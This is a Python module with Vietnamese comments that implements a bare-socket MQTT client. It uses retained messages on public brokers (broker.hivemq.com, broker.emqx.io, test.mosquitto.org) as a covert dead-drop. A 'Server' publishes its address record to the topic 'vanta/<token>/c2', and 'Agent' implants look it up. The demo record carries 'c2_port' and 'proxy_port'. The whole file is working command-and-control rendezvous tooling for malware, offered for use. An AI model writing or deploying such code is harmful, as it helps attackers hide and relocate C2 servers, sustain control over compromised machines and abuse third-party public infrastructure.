# rendezvous.py — sổ liên lạc công khai qua MQTT retained (broker công cộng, stdlib).
# Server: rendezvous.announce(token, record)  -> PUBLISH retain lên topic vanta/<token>/c2
# Agent : rendezvous.lookup(token, timeout)   -> record | None
import json
import os
import socket
import struct
import time
import uuid

BROKERS = [("broker.hivemq.com", 1883), ("broker.emqx.io", 1883), ("test.mosquitto.org", 1883)]


def _topic(token):
    return f"vanta/{token}/c2"


def _enc_len(n):
    out = bytearray()
    while True:
        d = n % 128
        n //= 128
        if n:
            out.append(d | 128)
        else:
            out.append(d)
            return bytes(out)


def _str(s):
    b = s.encode("utf-8")
    return struct.pack("!H", len(b)) + b


def _pkt(first, body):
    return bytes([first]) + _enc_len(len(body)) + body


def _read_pkt(s):
    """-> (type_byte, payload) | None khi hết kết nối."""
    def recv_n(n):
        buf = b""
        while len(buf) < n:
            d = s.recv(n - len(buf))
            if not d:
                return None
            buf += d
        return buf

    t = recv_n(1)
    if not t:
        return None
    mult, length = 1, 0
    while True:
        d = recv_n(1)
        if not d:
            return None
        b = d[0]
        length += (b & 127) * mult
        if not b & 128:
            break
        mult *= 128
    body = recv_n(length) if length else b""
    if body is None:
        return None
    return t[0], body


def _connect(broker, timeout=5.0):
    host, port = broker
    s = socket.create_connection((host, port), timeout=timeout)
    cid = "v" + uuid.uuid4().hex[:18]
    conn = _str("MQTT") + bytes([4, 2]) + struct.pack("!H", 30) + _str(cid)   # 3.1.1, clean, keepalive 30
    s.sendall(_pkt(0x10, conn))
    r = _read_pkt(s)
    if not r or r[0] != 0x20 or r[1][1:2] != b"\x00":
        s.close()
        raise OSError("MQTT CONNACK fail")
    return s


def _publish_raw(s, topic, payload_bytes, retain=True):
    body = _str(topic) + payload_bytes
    s.sendall(_pkt(0x30 | (1 if retain else 0), body))


def announce(token, record, brokers=None):
    """Đăng record (dict) lên tất cả broker chạy được. -> số broker thành công."""
    payload = json.dumps(record).encode("utf-8")
    ok = 0
    for b in (brokers or BROKERS):
        try:
            s = _connect(b)
            _publish_raw(s, _topic(token), payload, retain=True)
            s.sendall(b"\xe0\x00")          # DISCONNECT
            s.close()
            ok += 1
        except OSError:
            pass
    return ok


def withdraw(token, brokers=None):
    """Xoá retained message (payload rỗng)."""
    return _clear(token, brokers)


def _clear(token, brokers=None):
    ok = 0
    for b in (brokers or BROKERS):
        try:
            s = _connect(b)
            _publish_raw(s, _topic(token), b"", retain=True)
            s.sendall(b"\xe0\x00")
            s.close()
            ok += 1
        except OSError:
            pass
    return ok


def lookup(token, timeout=4.0, brokers=None):
    """Lấy record sớm nhất còn hiệu lực (retained) từ broker đầu tiên trả lời."""
    topic = _topic(token)
    for b in (brokers or BROKERS):
        try:
            s = _connect(b, timeout=min(timeout, 4.0))
        except OSError:
            continue
        s.settimeout(timeout)
        try:
            sub = struct.pack("!H", 1) + _str(topic) + bytes([0])
            s.sendall(_pkt(0x82, sub))
            deadline = time.time() + timeout
            while time.time() < deadline:
                pkt = _read_pkt(s)
                if not pkt:
                    break
                t, body = pkt
                if (t & 0xF0) == 0x30:                 # PUBLISH
                    tl = struct.unpack("!H", body[:2])[0]
                    if body[2:2 + tl].decode("utf-8", "ignore") == topic:
                        rest = body[2 + tl:]
                        # QoS0 không có packet id
                        if t & 0x06:                    # QoS > 0 → bỏ packet id
                            rest = rest[2:]
                        if not rest:
                            break                       # retained rỗng = đã xoá
                        try:
                            return json.loads(rest.decode("utf-8"))
                        except ValueError:
                            break
                elif (t & 0xF0) == 0x90:               # SUBACK
                    continue
        except (OSError, socket.timeout):
            pass
        finally:
            try:
                s.close()
            except OSError:
                pass
    return None


if __name__ == "__main__":
    import sys
    if len(sys.argv) >= 3 and sys.argv[1] == "announce":
        print(announce(sys.argv[2], {"host": "demo", "c2_port": 18443, "proxy_port": 18081, "ts": int(time.time())}))
    elif len(sys.argv) >= 3 and sys.argv[1] == "lookup":
        print(lookup(sys.argv[2]))
    elif len(sys.argv) >= 3 and sys.argv[1] == "clear":
        print(_clear(sys.argv[2]))
